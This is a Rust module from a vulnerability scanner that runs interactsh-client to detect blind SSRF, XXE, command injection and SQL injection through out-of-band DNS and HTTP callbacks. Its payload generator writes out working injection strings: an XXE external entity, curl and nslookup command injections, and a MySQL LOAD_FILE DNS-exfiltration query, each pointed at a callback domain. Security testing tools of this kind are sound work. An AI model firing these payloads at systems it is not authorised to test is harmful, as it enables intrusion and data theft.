//! Out-of-band (OOB) callback infrastructure for blind vulnerability detection.
//!
//! Wraps the `interactsh-client` CLI as a long-running subprocess to provide
//! OOB callback URLs. Scanner modules inject these URLs into test payloads;
//! when the target application makes a request to the callback URL, the
//! interaction is captured and correlated back to the originating payload.
//!
//! This module provides:
//! - [`InteractshSession`] — manages the `interactsh-client` subprocess lifecycle
//! - [`OobInteraction`] — a received callback interaction
//! - [`BlindPayload`] and [`BlindCategory`] — blind vulnerability payload templates
//! - [`correlate_interactions`] — matches interactions to correlation IDs

use std::fmt;
use std::path::PathBuf;
use std::process::Stdio;
use std::time::Duration;

use serde::{Deserialize, Serialize};
use tokio::io::{AsyncBufRead, AsyncBufReadExt, BufReader};
use tokio::process::ChildStdout;

use super::error::{Result, ScorchError};
use crate::runner::subprocess::{
    resolve_tool_path, spawn_owned_process, stop_owned_process, OwnedProcess,
    DEFAULT_TOOL_OUTPUT_LIMIT_BYTES,
};

/// Default timeout for polling OOB interactions after payload injection.
const DEFAULT_POLL_TIMEOUT: Duration = Duration::from_secs(10);

/// Maximum accepted size of one line from the long-lived client.
const INTERACTSH_LINE_LIMIT_BYTES: usize = 1_048_576;

/// Sentinel used when process infrastructure fails before yielding an exit status.
const TOOL_INFRASTRUCTURE_FAILURE_STATUS: i32 = -1;

/// A received OOB interaction from the Interactsh server.
///
/// Represents a single callback event — a DNS lookup, HTTP request, or other
/// protocol interaction that hit the generated OOB callback URL.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct OobInteraction {
    /// Protocol of the interaction (e.g., "dns", "http", "smtp").
    pub protocol: String,

    /// The unique session identifier (base domain without correlation prefix).
    #[serde(rename = "unique-id")]
    pub unique_id: String,

    /// Full interaction identifier including the correlation prefix.
    ///
    /// Format: `{correlation_id}.{unique_id}` — used to match interactions
    /// back to the payload that triggered them.
    #[serde(rename = "full-id")]
    pub full_id: String,

    /// Raw request data from the interaction (protocol-specific).
    #[serde(rename = "raw-request", default)]
    pub raw_request: Option<String>,

    /// Remote address of the interacting host.
    #[serde(rename = "remote-address", default)]
    pub remote_address: Option<String>,

    /// ISO 8601 timestamp of when the interaction occurred.
    #[serde(default)]
    pub timestamp: Option<String>,
}

/// Categories of blind vulnerabilities detectable via OOB callbacks.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum BlindCategory {
    /// Blind Server-Side Request Forgery.
    Ssrf,
    /// Blind XML External Entity injection.
    Xxe,
    /// Blind Remote Code Execution (command injection).
    Rce,
    /// Blind SQL Injection (data exfiltration via DNS/HTTP).
    Sqli,
}

impl fmt::Display for BlindCategory {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::Ssrf => write!(f, "Blind SSRF"),
            Self::Xxe => write!(f, "Blind XXE"),
            Self::Rce => write!(f, "Blind RCE"),
            Self::Sqli => write!(f, "Blind SQLi"),
        }
    }
}

/// A blind vulnerability test payload with an embedded OOB callback URL.
#[derive(Debug, Clone)]
pub struct BlindPayload {
    /// Unique identifier for correlating callbacks to this payload.
    pub correlation_id: String,
    /// Category of blind vulnerability being tested.
    pub category: BlindCategory,
    /// The rendered payload string ready for injection.
    pub payload: String,
    /// Human-readable description of the test.
    pub description: String,
}

/// Generate a callback URL by prepending a correlation ID to the base domain.
///
/// The resulting URL follows the Interactsh convention where subdomain prefixes
/// are used for correlation: `{correlation_id}.{base_domain}`.
#[must_use]
pub fn callback_url(base_domain: &str, correlation_id: &str) -> String {
    format!("{correlation_id}.{base_domain}")
}

/// Generate blind vulnerability payloads for a given OOB callback domain.
///
/// Produces payloads across all four blind categories (SSRF, XXE, RCE, `SQLi`),
/// each embedding the OOB callback URL for detection. The `param_name` is used
/// to create unique correlation IDs per injection point.
#[must_use]
pub fn generate_blind_payloads(base_domain: &str, param_name: &str) -> Vec<BlindPayload> {
    let mut payloads = Vec::new();

    // Blind SSRF — inject OOB URL into URL-accepting parameters
    let ssrf_id = format!("ssrf-{param_name}");
    let ssrf_url = callback_url(base_domain, &ssrf_id);
    payloads.push(BlindPayload {
        correlation_id: ssrf_id,
        category: BlindCategory::Ssrf,
        payload: format!("http://{ssrf_url}"),
        description: format!("Blind SSRF via parameter '{param_name}'"),
    });

    // Blind XXE — XML entity that fetches the OOB URL
    let xxe_id = format!("xxe-{param_name}");
    let xxe_url = callback_url(base_domain, &xxe_id);
    payloads.push(BlindPayload {
        correlation_id: xxe_id,
        category: BlindCategory::Xxe,
        payload: format!(
            "<?xml version=\"1.0\"?><!DOCTYPE foo [\
             <!ENTITY xxe SYSTEM \"http://{xxe_url}\">]>\
             <root>&xxe;</root>"
        ),
        description: format!("Blind XXE via parameter '{param_name}'"),
    });

    // Blind RCE — command injection payloads that trigger DNS/HTTP callbacks
    for (suffix, cmd_template, desc) in &[
        ("nslookup", "; nslookup {url}", "nslookup command injection"),
        ("curl", "$(curl http://{url})", "curl subshell injection"),
        ("backtick", "`nslookup {url}`", "backtick command injection"),
    ] {
        let rce_id = format!("rce-{param_name}-{suffix}");
        let rce_url = callback_url(base_domain, &rce_id);
        payloads.push(BlindPayload {
            correlation_id: rce_id,
            category: BlindCategory::Rce,
            payload: cmd_template.replace("{url}", &rce_url),
            description: format!("{desc} via parameter '{param_name}'"),
        });
    }

    // Blind SQLi — DNS exfiltration via database functions
    let sqli_id = format!("sqli-{param_name}");
    let sqli_url = callback_url(base_domain, &sqli_id);
    payloads.push(BlindPayload {
        correlation_id: sqli_id,
        category: BlindCategory::Sqli,
        payload: format!("' AND 1=(SELECT LOAD_FILE(CONCAT('\\\\\\\\','{sqli_url}','\\\\a')))-- -"),
        description: format!("Blind SQLi DNS exfiltration via parameter '{param_name}'"),
    });

    payloads
}

/// Extract the correlation ID from an interaction's `full_id`.
///
/// The `full_id` format is `{correlation_id}.{unique_id}`. This function
/// strips the `unique_id` suffix to recover the correlation prefix.
#[must_use]
pub fn extract_correlation_id(full_id: &str, unique_id: &str) -> Option<String> {
    let suffix = format!(".{unique_id}");
    full_id.strip_suffix(&suffix).map(String::from)
}

/// Match interactions against a set of known correlation IDs.
///
/// Returns tuples of `(correlation_id, interaction)` for each interaction
/// whose `full_id` matches one of the provided correlation IDs.
#[must_use]
pub fn correlate_interactions<'a>(
    interactions: &'a [OobInteraction],
    correlation_ids: &[String],
) -> Vec<(String, &'a OobInteraction)> {
    interactions
        .iter()
        .filter_map(|interaction| {
            let corr_id = extract_correlation_id(&interaction.full_id, &interaction.unique_id)?;
            if correlation_ids.contains(&corr_id) {
                Some((corr_id, interaction))
            } else {
                None
            }
        })
        .collect()
}

/// Manages an `interactsh-client` subprocess session.
///
/// Handles the full lifecycle: starting the client, extracting the base URL,
/// collecting interactions, and stopping the process. Unlike one-shot tool
/// wrappers that use the shared bounded executor, this maintains a persistent
/// subprocess because `interactsh-client` keeps an
/// ephemeral session alive for receiving callbacks.
pub struct InteractshSession {
    /// Requested executable name or path, retained for typed errors.
    program: String,
    /// Canonical executable selected for the session.
    resolved_program: PathBuf,
    /// The base callback domain (e.g., `abc123.oast.fun`).
    base_url: String,
    /// Handle and platform owner for the running `interactsh-client` process tree.
    child: OwnedProcess,
    /// Persistent reader for interaction lines produced after startup.
    stdout: BufReader<ChildStdout>,
    /// Total stdout bytes consumed across startup and polling.
    output_bytes: usize,
}

impl fmt::Debug for InteractshSession {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("InteractshSession")
            .field("program", &self.program)
            .field("base_url", &self.base_url)
            .field("resolved_program", &self.resolved_program)
            .field("process_group", &"<owned>")
            .field("child", &"<running>")
            .field("stdout", &"<piped>")
            .field("output_bytes", &self.output_bytes)
            .finish()
    }
}

impl InteractshSession {
    /// Start a session with an explicit client program.
    ///
    /// This is used by the tool adapter and its local lifecycle contract so
    /// executable selection remains observable without mutating global `PATH`.
    pub(crate) async fn start_with_arguments(program: &str, arguments: &[String]) -> Result<Self> {
        let resolved_program = resolve_tool_path(program)?;
        let mut command = tokio::process::Command::new(&resolved_program);
        command.args(arguments);
        Self::start_with_command(program, resolved_program, command).await
    }

    async fn start_with_command(
        program: &str,
        resolved_program: PathBuf,
        mut command: tokio::process::Command,
    ) -> Result<Self> {
        command
            .stdin(Stdio::null())
            .stdout(Stdio::piped())
            .stderr(Stdio::null())
            .kill_on_drop(true);
        let mut child = spawn_owned_process(command).map_err(|e| ScorchError::ToolFailed {
            tool: program.to_string(),
            status: TOOL_INFRASTRUCTURE_FAILURE_STATUS,
            stderr: e.to_string(),
        })?;

        let stdout = child.take_stdout().ok_or_else(|| ScorchError::ToolOutputParse {
            tool: program.to_string(),
            reason: "failed to capture stdout".to_string(),
        })?;

        let mut reader = tokio::io::BufReader::new(stdout);
        let mut base_url = String::new();
        let mut output_bytes = 0usize;

        // Read lines until we find the base URL (contains .oast. or similar pattern)
        let startup_timeout = Duration::from_secs(30);
        let deadline = tokio::time::Instant::now() + startup_timeout;

        loop {
            let remaining = DEFAULT_TOOL_OUTPUT_LIMIT_BYTES.saturating_sub(output_bytes);
            let line_limit = remaining.min(INTERACTSH_LINE_LIMIT_BYTES);
            let read_result =
                tokio::time::timeout_at(deadline, read_bounded_line(&mut reader, line_limit)).await;

            match read_result {
                Ok(Ok(None)) => {
                    // EOF — process exited
                    break;
                }
                Ok(Ok(Some((line, bytes_read)))) => {
                    output_bytes += bytes_read;
                    let trimmed = line.trim().to_string();

                    // Look for the base URL in the output
                    if let Some(url) = extract_base_url(&trimmed) {
                        base_url = url;
                        break;
                    }
                }
                Ok(Err(e)) => {
                    let _ = stop_owned_process(&mut child).await;
                    return Err(output_read_error(program, &e));
                }
                Err(_) => {
                    let _ = stop_owned_process(&mut child).await;
                    return Err(ScorchError::Cancelled {
                        reason: "interactsh-client did not produce a base URL within 30s"
                            .to_string(),
                    });
                }
            }
        }

        if base_url.is_empty() {
            let _ = stop_owned_process(&mut child).await;
            return Err(ScorchError::ToolOutputParse {
                tool: program.to_string(),
                reason: "could not extract base URL from output".to_string(),
            });
        }

        Ok(Self {
            program: program.to_string(),
            resolved_program,
            base_url,
            child,
            stdout: reader,
            output_bytes,
        })
    }

    /// The base callback domain for this session.
    #[must_use]
    pub fn base_url(&self) -> &str {
        &self.base_url
    }

    /// Canonical executable selected for this session.
    #[must_use]
    pub fn resolved_program(&self) -> &std::path::Path {
        &self.resolved_program
    }

    /// Generate a callback URL with the given correlation ID.
    #[must_use]
    pub fn callback_url(&self, correlation_id: &str) -> String {
        callback_url(&self.base_url, correlation_id)
    }

    /// Poll for interactions by waiting for the specified duration then
    /// reading any accumulated JSON lines from stdout.
    ///
    /// # Errors
    ///
    /// Returns an error if reading from the subprocess stdout fails.
    pub async fn poll(&mut self, timeout: Duration) -> Result<Vec<OobInteraction>> {
        let deadline = tokio::time::Instant::now() + timeout;
        let mut interactions = Vec::new();
        loop {
            let remaining = DEFAULT_TOOL_OUTPUT_LIMIT_BYTES.saturating_sub(self.output_bytes);
            let line_limit = remaining.min(INTERACTSH_LINE_LIMIT_BYTES);

            match tokio::time::timeout_at(deadline, read_bounded_line(&mut self.stdout, line_limit))
                .await
            {
                Err(_) | Ok(Ok(None)) => break,
                Ok(Ok(Some((line, bytes_read)))) => {
                    self.output_bytes += bytes_read;
                    if let Ok(interaction) = serde_json::from_str::<OobInteraction>(line.trim()) {
                        interactions.push(interaction);
                    }
                }
                Ok(Err(error)) => {
                    return Err(output_read_error(&self.program, &error));
                }
            }
        }
        Ok(interactions)
    }

    /// Poll with the default timeout.
    ///
    /// # Errors
    ///
    /// Returns an error if reading from the subprocess stdout fails.
    pub async fn poll_default(&mut self) -> Result<Vec<OobInteraction>> {
        self.poll(DEFAULT_POLL_TIMEOUT).await
    }

    /// Stop the session and kill the subprocess.
    ///
    /// # Errors
    ///
    /// Returns an error if the subprocess cannot be terminated.
    pub async fn stop(&mut self) -> Result<()> {
        stop_owned_process(&mut self.child).await.map_err(|error| ScorchError::ToolFailed {
            tool: self.program.clone(),
            status: TOOL_INFRASTRUCTURE_FAILURE_STATUS,
            stderr: error.to_string(),
        })
    }
}

fn output_limit_error(tool: &str) -> ScorchError {
    ScorchError::ToolOutputLimit {
        tool: tool.to_string(),
        stream: "stdout",
        limit_bytes: DEFAULT_TOOL_OUTPUT_LIMIT_BYTES,
    }
}

fn output_read_error(tool: &str, error: &std::io::Error) -> ScorchError {
    if error.kind() == std::io::ErrorKind::InvalidData {
        output_limit_error(tool)
    } else {
        ScorchError::ToolFailed {
            tool: tool.to_string(),
            status: TOOL_INFRASTRUCTURE_FAILURE_STATUS,
            stderr: error.to_string(),
        }
    }
}

async fn read_bounded_line<R>(
    reader: &mut R,
    limit_bytes: usize,
) -> std::io::Result<Option<(String, usize)>>
where
    R: AsyncBufRead + Unpin,
{
    let mut bytes = Vec::with_capacity(limit_bytes.min(8 * 1024));
    loop {
        let available = reader.fill_buf().await?;
        if available.is_empty() {
            return if bytes.is_empty() {
                Ok(None)
            } else {
                let byte_count = bytes.len();
                Ok(Some((String::from_utf8_lossy(&bytes).into_owned(), byte_count)))
            };
        }

        let newline = available.iter().position(|byte| *byte == b'\n');
        let consumed = newline.map_or(available.len(), |index| index + 1);
        if bytes.len().saturating_add(consumed) > limit_bytes {
            return Err(std::io::Error::new(
                std::io::ErrorKind::InvalidData,
                "interactsh output line exceeded the configured limit",
            ));
        }
        bytes.extend_from_slice(&available[..consumed]);
        reader.consume(consumed);

        if newline.is_some() {
            let byte_count = bytes.len();
            return Ok(Some((String::from_utf8_lossy(&bytes).into_owned(), byte_count)));
        }
    }
}

/// Extract the base OOB URL from an interactsh-client output line.
///
/// Looks for patterns like `abc123.oast.fun`, `abc123.oast.pro`,
/// `abc123.oast.live`, or `abc123.interact.sh` in log lines.
fn extract_base_url(line: &str) -> Option<String> {
    let oob_patterns = [".oast.fun", ".oast.pro", ".oast.live", ".oast.me", ".interact.sh"];

    line.split(|character: char| {
        !character.is_ascii_alphanumeric() && character != '.' && character != '-'
    })
    .find(|candidate| is_interactsh_domain(candidate, &oob_patterns))
    .map(str::to_string)
}

fn is_interactsh_domain(candidate: &str, suffixes: &[&str]) -> bool {
    suffixes.iter().any(|suffix| {
        candidate.strip_suffix(suffix).is_some_and(|prefix| {
            !prefix.is_empty() && prefix.split('.').all(is_valid_domain_label)
        })
    })
}

fn is_valid_domain_label(label: &str) -> bool {
    !label.is_empty()
        && !label.starts_with('-')
        && !label.ends_with('-')
        && label.chars().all(|character| character.is_ascii_alphanumeric() || character == '-')
}
